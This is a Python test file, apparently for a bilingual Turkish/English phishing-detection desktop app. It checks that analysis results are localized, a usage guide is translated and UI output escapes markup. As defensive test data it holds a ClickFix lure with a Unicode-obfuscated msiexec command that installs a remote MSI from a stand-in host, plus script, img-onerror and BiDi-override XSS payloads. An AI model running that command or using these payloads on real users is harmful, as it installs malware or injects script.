"""PAKET 7F Tests: Full TR/EN Deterministic Analysis Localization, v1.7.0 Usage Guide & UI/XSS Regression."""
from __future__ import annotations

import json
import os
import sys
import unittest
from pathlib import Path

os.environ.setdefault("QT_QPA_PLATFORM", "offscreen")

from PySide6.QtWidgets import QApplication

PROJECT_ROOT = Path(__file__).resolve().parents[2]
if str(PROJECT_ROOT) not in sys.path:
    sys.path.insert(0, str(PROJECT_ROOT))

from kalkan_ai.ai.prompt_manager import build_phishing_prompt, build_soc_assistant_prompt
from kalkan_ai.core.i18n import I18nManager
from kalkan_ai.ui.desktop.helpers import localize_analysis_text
from kalkan_ai.ui.desktop.pages.alerts_page import AlertsPage
from kalkan_ai.ui.desktop.widgets.risk_card import RiskResultCard
from kalkan_ai.ui.desktop.widgets.settings_dialog import SettingsDialog
from security_engine import KalkanSecurityEngine


class TestPkg7fI18nGuideAndUx(unittest.TestCase):
    @classmethod
    def setUpClass(cls) -> None:
        cls.app = QApplication.instance() or QApplication([])

    def test_new_clickfix_analysis_in_en_mode_has_zero_turkish_constants(self) -> None:
        eng = KalkanSecurityEngine()
        lure = (
            "Cloudflare Human Verification — I am not a robot. "
            "Verification Steps: Press Win+X, open Terminal, paste: "
            "𝑚𝑠𝑖𝑒𝑥𝑒𝑐.𝑒𝑥𝑒 /q /i          http:\\/evil.xyz\\/dropper.msi"
        )
        res_en = eng.analyze_message(lure, lang="en")
        self.assertEqual(res_en["saldiri_kategorisi"], "Phishing / Payment or Credential Lure")
        self.assertEqual(res_en["analiz_yontemi"], "Local rule-based fast triage; no LLM call made")
        self.assertIn("Do not open the link", res_en["onerilen_aksiyon"])
        self.assertIn("Local prescan detected multiple high-risk indicators", res_en["teknik_analiz"])
        self.assertNotIn("Yerel kural tabanlı", res_en["analiz_yontemi"])
        self.assertNotIn("Bağlantıyı açmayın", res_en["onerilen_aksiyon"])
        self.assertTrue(any("ClickFix social engineering pattern" in t for t in res_en["tespit_edilen_taktikler"]))

        # LLM prompt language directive
        p_en = build_phishing_prompt("hello", {"risk_score": 10}, lang="en")
        self.assertIn("Respond strictly in English", p_en)
        a_en = build_soc_assistant_prompt("summary?", {"ok": True}, lang="en")
        self.assertIn("Respond strictly in English", a_en)
        p_tr = build_phishing_prompt("merhaba", {"risk_score": 10}, lang="tr")
        self.assertNotIn("Respond strictly in English", p_tr)

    def test_legacy_turkish_db_record_renders_fully_in_english_on_retranslate(self) -> None:
        legacy_tr_result = {
            "durum": "TEHLIKELI",
            "risk_skoru": 85,
            "risk_level": "CRITICAL",
            "saldiri_kategorisi": "Oltalama / ödeme veya kimlik bilgisi tuzağı",
            "analiz_yontemi": "Yerel kural tabanlı hızlı triyaj; LLM çağrısı yapılmadı",
            "onerilen_aksiyon": (
                "Bağlantıyı açmayın ve ödeme ya da kimlik bilgisi girmeyin. İlgili kurumla, "
                "mesajdaki iletişim bilgilerini kullanmadan, bildiğiniz resmî kanaldan doğrulayın."
            ),
            "teknik_analiz": (
                "Yerel ön tarama; yüksek riskli işaretleri birlikte buldu: "
                "ClickFix sosyal mühendislik kalıbı (Win+X / Win+R ile komut çalıştırma yönlendirmesi). "
                "Bağlantının gerçekliği bu taramada doğrulanmadı."
            ),
            "tespit_edilen_taktikler": [
                "ClickFix sosyal mühendislik kalıbı (Win+X / Win+R ile komut çalıştırma yönlendirmesi)",
                "Sahte CAPTCHA doğrulaması üzerinden komut/pano çalıştırma (ClickFix) tuzağı",
            ],
            "on_tarama": {
                "flags": [
                    "Gizlenmiş veya uzak paket çalıştıran msiexec.exe komutu tespit edildi (remote_msi)",
                    "Unicode (NFKC/homoglyph/BiDi) veya karışık eğik çizgi ile komut/URL gizleme tespit edildi",
                ]
            },
            "risk_breakdown": [
                {
                    "code": "clickfix_or_obfuscated_exec",
                    "points": 55,
                    "description_tr": "ClickFix sosyal mühendislik kalıbı (Win+X / Win+R ile komut çalıştırma yönlendirmesi)",
                }
            ],
        }

        card = RiskResultCard()
        try:
            card.set_result(legacy_tr_result)
            card.set_language_texts(
                lang="en",
                empty_badge="NO EVENT",
                empty_title="Select an event",
                empty_placeholder="Details here",
                action_title="Recommended Action",
            )
            self.assertEqual(card.category_label.text(), "Phishing / Payment or Credential Lure")
            self.assertEqual(card.method_label.text(), "Local rule-based fast triage; no LLM call made")
            self.assertIn("Do not open the link", card.action_text.text())

            rendered = card.detail_browser.toHtml()
            self.assertIn("Technical Analysis:", rendered)
            self.assertIn("Detected Tactics:", rendered)
            self.assertIn("Local Prescan Findings:", rendered)
            self.assertIn("Deterministic Risk Breakdown:", rendered)
            self.assertIn("ClickFix social engineering pattern", rendered)
            self.assertIn("Fake CAPTCHA verification", rendered)
            self.assertIn("Obfuscated or remote-package msiexec.exe", rendered)
            self.assertIn("Unicode (NFKC/homoglyph/BiDi) or mixed-slash", rendered)
            for leftover in (
                "Yerel Ön Tarama Bulguları:",
                "Teknik Analiz:",
                "Deterministik Risk Kırılımı:",
                "Yerel kural tabanlı",
                "ClickFix sosyal mühendislik",
            ):
                self.assertNotIn(leftover, rendered)
        finally:
            card.close()
            card.deleteLater()

    def test_v170_usage_guide_bilingual_tr_en_retranslate(self) -> None:
        dlg = SettingsDialog(i18n=I18nManager(language="tr"))
        try:
            tr_blob = "\n".join(f"{t.text()} {b.text()}" for _c, t, b, _k in dlg._guide_cards)
            for term in ("ClickFix", "BOD 26-04", ".vscode", "FTS5 RAG", "GGUF", "Demo"):
                self.assertIn(term, tr_blob)

            dlg.retranslate_ui(I18nManager(language="en"))
            en_blob = "\n".join(f"{t.text()} {b.text()}" for _c, t, b, _k in dlg._guide_cards)
            for term in ("ClickFix", "BOD 26-04", ".vscode", "FTS5 RAG", "GGUF", "Demo Mode", "Forensic Triage"):
                self.assertIn(term, en_blob)
        finally:
            dlg.close()
            dlg.deleteLater()

    def test_redteam_xss_and_bidi_safety_through_localization_and_alerts_layout(self) -> None:
        hostile = "Oltalama / ödeme veya kimlik bilgisi tuzağı <script>alert(1)</script>\u202e <img src=x onerror=alert(1)>"
        loc = localize_analysis_text(hostile, lang="en")
        self.assertIn("Phishing / Payment or Credential Lure", loc)
        self.assertNotIn("\u202e", loc)

        card = RiskResultCard()
        try:
            card.set_language_texts(
                lang="en",
                empty_badge="EMPTY",
                empty_title="Empty",
                empty_placeholder="Empty",
                action_title="Recommended Action",
            )
            card.set_result({
                "risk_skoru": 80,
                "risk_level": "HIGH",
                "saldiri_kategorisi": hostile,
                "teknik_analiz": hostile,
                "onerilen_aksiyon": hostile,
            })
            rendered = card.detail_browser.toHtml()
            self.assertNotIn("<script>alert(1)</script>", rendered)
            self.assertIn("&lt;script&gt;", rendered)
            self.assertNotIn("\u202e", rendered)
        finally:
            card.close()
            card.deleteLater()

        # AlertsPage Source column has room for "Manual message" without premature truncation
        page = AlertsPage()
        try:
            self.assertGreaterEqual(page.table.columnWidth(2), 130)
        finally:
            page.close()
            page.deleteLater()

        # Verify tr.json == en.json exact parity
        tr_data = json.loads((PROJECT_ROOT / "kalkan_ai" / "locales" / "tr.json").read_text(encoding="utf-8"))
        en_data = json.loads((PROJECT_ROOT / "kalkan_ai" / "locales" / "en.json").read_text(encoding="utf-8"))
        self.assertEqual(set(tr_data.keys()), set(en_data.keys()))


if __name__ == "__main__":
    unittest.main()
